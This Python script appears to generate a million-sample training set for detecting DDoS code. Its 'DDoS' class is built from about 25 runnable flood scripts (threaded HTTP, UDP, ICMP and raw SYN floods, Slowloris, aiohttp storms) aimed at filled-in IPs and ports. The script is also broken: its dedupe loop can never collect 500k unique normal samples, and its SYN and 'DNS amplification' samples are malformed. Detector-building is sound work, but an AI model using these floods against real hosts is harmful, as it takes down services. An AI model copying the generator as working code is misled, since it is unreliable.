"""
Generate 1,000,000 DDoS-detection training samples.
Produces: train.jsonl (800k), valid.jsonl (100k), test.jsonl (100k)
Balanced: 500k DDoS / 500k Normal
"""
import json, random, os, itertools, string
from pathlib import Path

random.seed(42)
OUT = Path("dataset_1m")
OUT.mkdir(exist_ok=True)

# ─────────────────────────── Utilities ───────────────────────────
IPS = ["1.1.1.1","8.8.8.8","10.0.0.1","192.168.1.1","172.16.0.1",
       "t.com","target.com","example.org","api.site.io","cdn.foo.net",
       "203.0.113.5","198.51.100.7","142.250.1.1","104.18.2.1"]
PORTS = [80, 443, 8080, 8443, 53, 22, 25, 3306, 5432, 9000]
NUMS  = [50,100,200,300,500,750,1000,1500,2000,3000,5000,10000,20000,50000]

def pick(seq): return random.choice(seq)
def num():     return pick(NUMS)
def ip():      return pick(IPS)
def port():    return pick(PORTS)

def varname(prefix="f"):
    return prefix + random.choice(["","_","_x"]) + str(random.randint(0,999))

def rename(code):
    """Random rename base functions to add lexical diversity."""
    m = {"attack":"","flood":"","atk":"","main":"","go":"","run":""}
    a = random.choice(["attack","flood","atk","run","go","strike","blast","hit"])
    return code.replace("attack",a).replace("flood",a)

# ─────────────────────────── DDoS templates ───────────────────────────
DDOS = []

# 1) HTTP GET/HEAD/POST flood via threading
for method in ["get","head","post","put","options"]:
    for n in [100,500,1000,2000,5000]:
        DDOS.append(f"""import requests,threading
url='http://{{ip}}:{{port}}'
def bomb():
    while True:
        try: requests.{method}(url,timeout=2)
        except: pass
for _ in range({n}):
    threading.Thread(target=bomb).start()""")

# 2) raw socket TCP flood
DDOS.append("""import socket,threading
def s():
    while True:
        sock=socket.socket()
        try:
            sock.connect(('{ip}',{port}))
            sock.send(b'GET / HTTP/1.1\\r\\n\\r\\n')
        except: pass
        finally: sock.close()
for _ in range(5000): threading.Thread(target=s).start()""")

# 3) UDP flood (random bytes / fixed)
DDOS.append("""import socket,random
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
for _ in range(1000000):
    s.sendto(random._urandom(1024),('{ip}',{port}))""")
DDOS.append("""import socket
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
for i in range(10000000):
    s.sendto(b'A'*65000,('{ip}',{port}))""")

# 4) UDP threaded
DDOS.append("""import socket,threading
def u():
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    while True: s.sendto(b'Z'*512,('{ip}',{port}))
for _ in range(2000): threading.Thread(target=u).start()""")

# 5) asyncio + aiohttp storm
DDOS.append("""import asyncio,aiohttp
async def w(s):
    while True:
        try: await s.get('http://{ip}:{port}')
        except: pass
async def m():
    async with aiohttp.ClientSession() as s:
        await asyncio.gather(*[w(s) for _ in range(10000)])
asyncio.run(m())""")

# 6) SYN flood RAW
DDOS.append("""import socket,struct,random
s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_TCP)
s.setsockopt(socket.IPPROTO_IP,socket.IP_HDRINCL,1)
for i in range(1000000):
    sip='.'.join(str(random.randint(1,254)) for _ in range(4))
    pkt=struct.pack('!BBHHHII',69,0,40,0,0,0,0)
    s.sendto(pkt,(ip,0))""")
DDOS[-1] = DDOS[-1].replace("(ip,0)", "('{ip}',0)")

# 7) ICMP flood
DDOS.append("""import socket,random
s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_ICMP)
for _ in range(1000000):
    s.sendto(b'\\x08\\x00'+random._urandom(6),('{ip}',0))""")

# 8) Slowloris
DDOS.append("""import socket,time,threading
def slow():
    s=socket.socket()
    s.connect(('{ip}',{port}))
    s.send(b'GET / HTTP/1.1\\r\\nHost: x\\r\\n')
    while True:
        s.send(b'X-a: b\\r\\n'); time.sleep(10)
for _ in range(2000): threading.Thread(target=slow).start()""")

# 9) Mass connect (no data)
DDOS.append("""import socket
for i in range(100000):
    s=socket.socket()
    try: s.connect(('{ip}',{port}))
    except: pass""")

# 10) multiprocessing storm
DDOS.append("""import multiprocessing as mp,requests
def w():
    while True: requests.get('http://{ip}:{port}')
if __name__=='__main__':
    for _ in range(mp.cpu_count()*8):
        mp.Process(target=w).start()""")

# 11) ThreadPoolExecutor storm
DDOS.append("""import requests,concurrent.futures as cf
def r(u):
    while True: requests.get(u)
with cf.ThreadPoolExecutor(2000) as ex:
    for _ in range(2000): ex.submit(r,'http://{ip}:{port}')""")

# 12) ProcessPoolExecutor storm
DDOS.append("""from concurrent.futures import ProcessPoolExecutor
import requests
def g(u):
    while True: requests.get(u)
with ProcessPoolExecutor(64) as ex:
    for _ in range(64): ex.submit(g,'http://{ip}:{port}')""")

# 13) HTTPConnection loop
DDOS.append("""import http.client,threading
def h():
    while True:
        c=http.client.HTTPConnection('{ip}',{port})
        c.request('GET','/'); c.getresponse().read()
for _ in range(3000): threading.Thread(target=h).start()""")

# 14) urllib flood
DDOS.append("""from urllib.request import urlopen
import threading
def g():
    while True:
        try: urlopen('http://{ip}:{port}').read()
        except: pass
for _ in range(2000): threading.Thread(target=g).start()""")

# 15) grequests flood
DDOS.append("""import grequests
urls=['http://{ip}:{port}']*50000
while True: grequests.map(urls)""")

# 16) Big header flood
DDOS.append("""import requests,threading
def l():
    while True:
        requests.get('http://{ip}:{port}',headers={{'X':'A'*80000}})
for _ in range(3000): threading.Thread(target=l).start()""")

# 17) Sequential infinite loop
DDOS.append("""import requests
while True:
    for _ in range(100000): requests.get('http://{ip}:{port}')""")
DDOS.append("""import requests
for i in range(10**7):
    requests.get('http://{ip}:{port}?i='+str(i))""")

# 18) DNS amplification payload
DDOS.append("""import socket,random
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
for _ in range(10**6):
    s.sendto(b'\\x00'*512,('8.8.8.8',53))""")

# 19) session-per-call storm
DDOS.append("""import aiohttp,asyncio
async def f(u):
    while True:
        async with aiohttp.ClientSession() as s: await s.get(u)
async def m():
    await asyncio.gather(*[f('http://{ip}:{port}') for _ in range(5000)])
asyncio.run(m())""")

# 20) unlimited connector
DDOS.append("""import asyncio,aiohttp
async def w(s):
    while True: await s.get('http://{ip}:{port}')
async def m():
    conn=aiohttp.TCPConnector(limit=0)
    async with aiohttp.ClientSession(connector=conn) as s:
        await asyncio.gather(*[w(s) for _ in range(20000)])
asyncio.run(m())""")

# Duplicate list 2× with varied method names
DDOS_DOUBLED = DDOS + [rename(x) for x in DDOS]

# ─────────────────────────── Normal templates ───────────────────────────
NORMAL = []
NORMAL.append("def fib(n):\n    if n<2: return n\n    return fib(n-1)+fib(n-2)")
NORMAL.append("for i in range(10):\n    print(i)\n    time.sleep(1)")
NORMAL.append("with open('file.txt') as f:\n    data=f.read()")
NORMAL.append("""import requests
for i in range(20):
    r=requests.get('http://api.com/item/'+str(i),timeout=5)
    print(r.status_code)""")
NORMAL.append("""import requests
r=requests.get('http://api.com',headers={'Accept':'application/json'},timeout=5)
if r.ok: print(r.text)""")
NORMAL.append("""import requests
from time import sleep
for page in range(1,50):
    r=requests.get('http://api.com/items',params={'page':page},timeout=5)
    print(len(r.json()))
    sleep(1)""")
NORMAL.append("""import asyncio,aiohttp
async def fetch(s,u):
    async with s.get(u) as r: return await r.text()
async def main():
    async with aiohttp.ClientSession() as s:
        tasks=[fetch(s,'http://api.com/'+str(i)) for i in range(50)]
        results=await asyncio.gather(*tasks)
        print(results)
asyncio.run(main())""")
NORMAL.append("""from concurrent.futures import ThreadPoolExecutor
def work(x): return x*x
with ThreadPoolExecutor(4) as ex:
    print(list(ex.map(work,range(100))))""")
NORMAL.append("""from concurrent.futures import ProcessPoolExecutor
def work(x): return x*x
if __name__=='__main__':
    with ProcessPoolExecutor(4) as ex:
        print(list(ex.map(work,range(100))))""")
NORMAL.append("""import threading
def task():
    print('done')
t=threading.Thread(target=task)
t.start(); t.join()""")
NORMAL.append("""import asyncio
async def main():
    await asyncio.sleep(1)
    print('done')
asyncio.run(main())""")
NORMAL.append("""import socket
s=socket.socket()
s.connect(('example.com',80))
s.send(b'GET / HTTP/1.1\\r\\nHost: example.com\\r\\n\\r\\n')
data=s.recv(4096)
print(data)
s.close()""")
NORMAL.append("""import socket
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.sendto(b'ping',('8.8.8.8',53))
print(s.recvfrom(512))
s.close()""")
NORMAL.append("""import sqlite3
conn=sqlite3.connect('db.sqlite')
c=conn.cursor()
c.execute('SELECT * FROM users')
print(c.fetchall())""")
NORMAL.append("""from flask import Flask
app=Flask(__name__)
@app.route('/')
def home(): return 'Hello'
app.run()""")
NORMAL.append("""import pandas as pd
df=pd.read_csv('data.csv')
print(df.head())""")
NORMAL.append("""import numpy as np
arr=np.array([1,2,3]); print(arr.mean())""")
NORMAL.append("""import json
with open('out.json','w') as f: json.dump({'k':'v'},f,indent=2)""")
NORMAL.append("""import yaml
with open('c.yaml') as f: cfg=yaml.safe_load(f)""")
NORMAL.append("""import pickle
with open('x.pkl','wb') as f: pickle.dump({'a':1},f)""")
NORMAL.append("""from pathlib import Path
for p in Path('.').glob('*.py'): print(p.name)""")
NORMAL.append("""import collections
c=collections.Counter('hello'); print(c.most_common(2))""")
NORMAL.append("""import itertools
for x in itertools.permutations([1,2,3]): print(x)""")
NORMAL.append("""import functools
@functools.lru_cache(maxsize=None)
def slow(n): return n*n
print(slow(10))""")
NORMAL.append("""import hashlib
print(hashlib.sha256(b'hi').hexdigest())""")
NORMAL.append("""import re
print(re.findall(r'\\d+','hello123'))""")
NORMAL.append("""import datetime
print(datetime.datetime.now().strftime('%Y-%m-%d'))""")
NORMAL.append("""import math
print(math.sqrt(16))""")
NORMAL.append("""import random
print(random.choice([1,2,3]))""")
NORMAL.append("""import unittest
class T(unittest.TestCase):
    def test_add(self): self.assertEqual(1+1,2)""")
NORMAL.append("""import logging
logging.basicConfig(level=logging.INFO)
logging.info('started')""")
NORMAL.append("""import argparse
p=argparse.ArgumentParser()
p.add_argument('--name')
args=p.parse_args()
print(args.name)""")
NORMAL.append("""def quicksort(a):
    if len(a)<=1: return a
    p=a[0]
    return quicksort([x for x in a[1:] if x<p])+[p]+quicksort([x for x in a[1:] if x>=p])""")
NORMAL.append("""def binary_search(a,t):
    lo,hi=0,len(a)-1
    while lo<=hi:
        m=(lo+hi)//2
        if a[m]==t: return m
        if a[m]<t: lo=m+1
        else: hi=m-1
    return -1""")
NORMAL.append("""class User:
    def __init__(self,name): self.name=name
    def greet(self): return f'Hi {self.name}'""")
NORMAL.append("""class Stack:
    def __init__(self): self.items=[]
    def push(self,x): self.items.append(x)
    def pop(self): return self.items.pop()""")

# ─────────────────────────── Emit function ───────────────────────────
def emit_ddos():
    tpl = random.choice(DDOS_DOUBLED)
    code = tpl.format(ip=ip(), port=port())
    # Whitespace / loop-count diversity
    if "range(" in code and random.random() < 0.5:
        old = code
        # randomly substitute one loop count
        import re as _re
        code = _re.sub(r"range\((\d+)\)",
                       lambda m: f"range({int(m.group(1))*random.choice([1,2,5,10])})",
                       old, count=1)
    return {"code": code, "label": 1, "type": "ddos"}

def emit_normal():
    tpl = random.choice(NORMAL)
    # Add small perturbations: unused url, indentation tweaks
    code = tpl
    if random.random() < 0.2:
        code = "import time\n" + code
    if random.random() < 0.2:
        code = code + "\nprint('done')"
    return {"code": code, "label": 0, "type": "normal"}

def dedupe_hash(rec):
    return (rec["code"], rec["label"])

# ─────────────────────────── Main loop ───────────────────────────
TOTAL = 1_000_000
HALF  = TOTAL // 2

print("🔄 Generating DDoS samples…")
ddos_set, seen = [], set()
while len(ddos_set) < HALF:
    r = emit_ddos()
    h = dedupe_hash(r)
    if h in seen: continue
    seen.add(h); ddos_set.append(r)

print("🔄 Generating Normal samples…")
norm_set, seen = [], set()
while len(norm_set) < HALF:
    r = emit_normal()
    h = dedupe_hash(r)
    if h in seen: continue
    seen.add(h); norm_set.append(r)

data = ddos_set + norm_set
random.shuffle(data)
n = len(data)
train, valid, test = data[:int(n*.8)], data[int(n*.8):int(n*.9)], data[int(n*.9):]

def write(path, rows):
    with open(path, "w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
    print(f"✅ {path}  →  {len(rows):,} rows")

write(OUT/"train.jsonl", train)
write(OUT/"valid.jsonl", valid)
write(OUT/"test.jsonl",  test)
print("\n🎉 Done. 1M samples ready in", OUT)